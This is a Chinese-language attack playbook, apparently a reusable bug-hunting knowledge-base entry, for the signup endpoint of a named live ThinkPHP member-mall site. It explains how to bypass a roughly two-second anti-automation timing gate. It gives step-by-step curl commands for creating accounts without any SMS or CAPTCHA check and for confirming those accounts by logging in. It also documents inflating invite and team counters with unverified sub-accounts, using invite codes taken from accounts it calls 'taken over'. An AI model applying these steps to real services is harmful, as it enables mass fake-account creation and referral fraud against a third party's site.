# 会员商城 POST /signup 注册面：~2s 客户端停留时间门绕过 + 自助建号 + 邀请计数刷量

## 一句话
`POST /signup` 的 `{"code":false,"msg":"操作异常"}`（35B）**不是**字段错误、风控或编码问题，而是「GET /signup 取 `__reghash__` → POST 提交」之间**停留时间不足约 2 秒**时抛出的反自动化兜底语。显式等待 ≥2s 后，同一套字段直接进入真实字段校验，无需短信码/图形码/频控即可自助建号；注册实际必填的 7 位邀请码**直接印在每个会员首页正文**，可用它注册未实名子号并抬高父账号的「邀请人数 / 当前团队人数」计数器。

## 前置
- 目标：ThinkPHP 会员商城 `https://<host>`（本例 www.szcp5w.cc，同站指纹 V5.1.41 LTS）
- 零账号即可开始；只需目标可达
- 需要任意一个**已接管账号首页上的真实 7 位邀请码**（`GET /mobile/member/index` 正文直接印出，无需社工/猜解）
- 手机号用虚构保留段 `199000000xx` 即可，不碰真实用户
- 信道：必须直连（`requests.Session(trust_env=False)` 或 `curl -sk --noproxy '*'`）。走录制/改写型 mitm 代理会 TLS EOF 或改写 body → 全阴性假结论
- 串行，间隔按需 ≥1.3s；注册是写操作，验证够用即停

## 核心：停留时间门（★ 本条的真正判据）
唯一变量 = `GET /signup` 取到 `__reghash__` 后到 `POST /signup` 之间的停留秒数；字段集、会话、客户端环境完全相同：

| 停留 | HTTP / 长度 | 响应 |
|---|---|---|
| ~1.3s | 200 / 35B | `{"code":false,"msg":"操作异常"}` |
| 2.0s（不带 invita_code） | 200 / 41B | `{"code":false,"msg":"请输入邀请码"}` |
| 3.0s | 200 / 56B | `{"code":200,"msg":"注册成功","url":"/index/index"}` |
| 5.0s | 200 / 56B | 同上 |
| 8.0s | 200 / 56B | 同上 |

⇒ 门限落在 (1.3s, 2.0s]，约 2 秒。**这是一条纯客户端可等待绕过的反自动化门。**

35B「操作异常」在以下 9 种变体下逐字节一致，证明 Content-Type / 请求头 / 登录态 / token 都不是分叉变量：
urlencoded、multipart/form-data、application/json、`Accept: application/json`、纯表单（无 XHR 头无 Referer）、带 /signin 页 `__token__`、登录态会话内提交、同 hash 重放、跨会话 hash —— 全部 35B（<1.5s 前提下）。

### 方法论教训（重要）
「统一兜底语」出现时，**先把时间当变量做二分**（例如 1.3s / 2s / 3s / 5s 四档），再怀疑字段或编码。本例前序 34 个字段变体实验全部被这条时间门遮蔽成同一句「操作异常」，被误判为「此路不通」。

## 完整字段契约（每层都有独立报错，可作为「非统一拦截」的正向判据）
| 条件 | HTTP | 长度 | 响应 |
|---|---|---|---|
| 停留 <1.5s（任意字段集） | 200 | 35B | `{"code":false,"msg":"操作异常"}` |
| 停留 ≥2s，不传/空 `invita_code` | 200 | 41B | `{"code":false,"msg":"请输入邀请码"}` |
| `invita_code=1`（短码） | 200 | 51B | `{"code":false,"msg":"请输入最少7位邀请码"}` |
| `invita_code=9999999`（7 位但不存在） | 200 | 39B | `{"code":402,"msg":"推荐人不存在"}` |
| 跨会话 `__reghash__` | 200 | 47B | `{"code":false,"msg":"验证失败，请重试"}` |
| 同会话 hash 隔 10s 复用 | 200 | 47B | 同上 |
| 全字段正确 + 停留 ≥2s | 200 | 56B | `{"code":200,"msg":"注册成功","url":"/index/index"}` |

要点：
- 注册页 placeholder 写「请输入邀请码（选填）」，**服务端实为必填**（41B 打脸）。
- 服务端真实查库校验推荐人（39B `code:402`），不是格式走过场。
- `__reghash__` 绑 PHPSESSID 且一次性/有时效。

## 无任何验证码环节（直接证据）
`GET /signup/code`、`/signup/sendsms`、`/signup/captcha` 三者全部返回与 `GET /signup` 逐字节同形的 5605B 注册页（pathinfo 段被控制器忽略，不存在独立短信/图形码 action）；`/captcha` 是可访问 PNG（think-captcha 已装但注册流程从不校验）。全流程注册未提交任何短信码、图形码。

## 复现步骤
```bash
H='https://<host>'
curl -sk --noproxy '*' -c cj.txt "$H/signup" -o s.html
HASH=$(grep -oE 'name="__reghash__" value="[^"]+"' s.html | sed 's/.*value="//;s/"$//')
sleep 3        # ★ 关键：≥2s，推荐 3~8s
curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/signup" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/signup" \
  --data-urlencode 'username=测试甲' --data-urlencode 'mobile=19900000052' \
  --data-urlencode 'password=ab123456' --data-urlencode 'relpy=ab123456' \
  --data-urlencode "invita_code=<7位真实邀请码>" --data-urlencode "__reghash__=$HASH"
# 期望 200 / 56B / code:200 注册成功
```

### 落库自证（别停在回显）
```bash
curl -sk --noproxy '*' -c cj2.txt "$H/signin" -o si.html
T=$(grep -oE 'name="__token__" value="[^"]+"' si.html | sed 's/.*value="//;s/"$//')
curl -sk --noproxy '*' -b cj2.txt -c cj2.txt -X POST "$H/signin" \
  -d "mobile=19900000052&password=ab123456&__token__=$T"
# 期望 200 / 56B {"code":200,"msg":"登陆成功"}
curl -sk --noproxy '*' -b cj2.txt "$H/mobile/member/index" -o m.html
# 期望 200 / ~14436B，正文含 19900000052，页内自带该账号邀请码、余额 0.00、股权 0
```

## 邀请码来源（无需社工）
每个已接管账号的 `/mobile/member/index` 正文直接印出自己的 7 位邀请码。取到后即可在该账号名下注册子号。

## 邀请计数刷量（实测部分）
用父账号的邀请码注册 1 个未实名子号后：
- `GET /mobile/team/index`：「当前团队人数」13 → **14**（逐行 diff 仅此一处）；「已成功邀请用户」仍 13
- `GET /mobile/myteam/index`：10799B，「邀请人数 **14**」「已实名人数 **13**」+ 新增行「测试戊 / 199****0061 / 未实名」
- 总条数 14

⇒ 两个独立读数一致：**注册即计入邀请人数，不校验实名**；「已实名人数」是独立的第二计数器。

## 影响链边界（别写过头）
- **已实测**：① 无限自助注册（无短信/图形码/频控，2s 等待即通）；② 邀请码零成本获取；③ 未实名子号真实抬高「邀请人数 / 当前团队人数」。
- **未实测（如实降级）**：未证明未实名子号能推进 tpry 特批门或团队奖励门。同账号注册 2 个子号前后 `GET /mobile/member/tpry` 恒 200/10217B 且 md5 逐字节不变；领奖按钮态与「已实名 13 人」一致 → 两道门大概率按**已实名人数**而非邀请人数判定。
- 因此定级 **high**：注册面与邀请刷量成立，但「送进资金」的最后一步卡在实名，未闭合。

## 常见失败原因
1. **停留不足 2s（最常见）** → 35B 操作异常。旧判据把它当成「空邀请码的终态」是错的：≥2s 且空邀请码时是 41B「请输入邀请码」。
2. 复用/跨会话 `__reghash__` → 47B「验证失败，请重试」。每发必须重新 GET 并沿用同一 PHPSESSID。
3. 走平台 mitm 代理 → TLS EOF / body 被改写，表现为全阴性。
4. `invita_code` 不足 7 位 → 51B；7 位但不存在 → 39B `code:402`（不是「操作异常」）。
5. 用了真实号段且被占用 → 换 `199000000xx` 虚构保留段。
6. 只看到 35B 就收工 → 先把停留拉到 3~8s 再判定。

## 修正说明（对旧条目的判据更正）
本条目合并自同 code 旧条目。旧条目把「空 invita_code → 200/35B 操作异常」列为稳定三态之一，并建议节流 1.25s——1.25s 恰好落在时间门下方，故该 35B 实为时间门伪影。正确基线应为：**停留 3~8s + 空邀请码 → 41B「请输入邀请码」**。旧的 56B/39B/35B 三态表请按上表重读。

## 副作用与合规
- 站点无注销入口。本轮在 199000000 保留段真实新建 6 个会员账号（口令统一测试口令），全部未实名、余额 0；父账号团队各新增 1~2 个未实名子号。
- 未领取任何奖励档位、未产生资金变动、未提现、未改他人数据。
- 复用者请自控数量、用保留号段、验证即停。